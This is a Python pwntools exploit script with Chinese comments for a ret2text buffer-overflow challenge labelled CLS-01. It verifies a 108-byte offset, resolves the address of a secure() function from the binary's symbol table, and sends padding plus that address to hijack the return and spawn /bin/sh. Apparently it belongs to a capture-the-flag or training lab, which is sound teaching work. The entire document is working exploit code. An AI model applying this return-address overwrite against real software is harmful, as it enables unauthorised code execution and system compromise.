#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CLS-01 ret2text 利用脚本
=========================
思路：
  1. checksec 确认 No PIE / No canary / NX enabled，函数地址在装载期固定；
  2. cyclic + corefile 自检 s[100] 到返回地址的偏移（本工具链规范下为 108）；
  3. 从 ELF 符号表动态解析 secure() 地址（不硬编码）；
  4. payload = 108 字节填充 + p32(secure)，函数返回时 EIP 跳转到 secure，
     其中 system("/bin/sh") 直接给出 shell。

运行：python3 exp.py
"""
import sys
from pathlib import Path

# 让 exp 可独立运行时导入公共库
sys.path.insert(0, str(Path(__file__).resolve().parent.parent.parent / "common"))
import pwnkit                                        # noqa: E402
from pwn import p32, log                            # noqa: E402

BINARY = str(Path(__file__).resolve().parent / "ret2text")


def build_payload(elf) -> bytes:
    secure_addr = elf.symbols["secure"]
    log.info(f"secure() 动态解析地址 = {secure_addr:#x}")
    payload = b"A" * pwnkit.CANONICAL_OFFSET + p32(secure_addr)
    return payload


def main() -> int:
    elf = pwnkit.setup(BINARY)

    # 偏移自检：实测值必须等于编译规范常量，否则立即失败
    pwnkit.assert_offset(BINARY, pwnkit.CANONICAL_OFFSET)

    io = pwnkit.start(BINARY)
    io.recvline()                       # 消费 banner
    io.sendline(build_payload(elf))

    ok, data = pwnkit.check_shell(io)
    print(data.decode("utf-8", "replace"))
    evidence = pwnkit.evidence_path(__file__, f"run_{pwnkit.stamp()}.log")
    pwnkit.save_evidence(__file__, evidence.name, data.decode("utf-8", "replace"))

    if ok:
        log.success("ret2text 成功拿到 shell")
        return 0
    log.failure("ret2text 利用失败")
    return 1


if __name__ == "__main__":
    sys.exit(main())
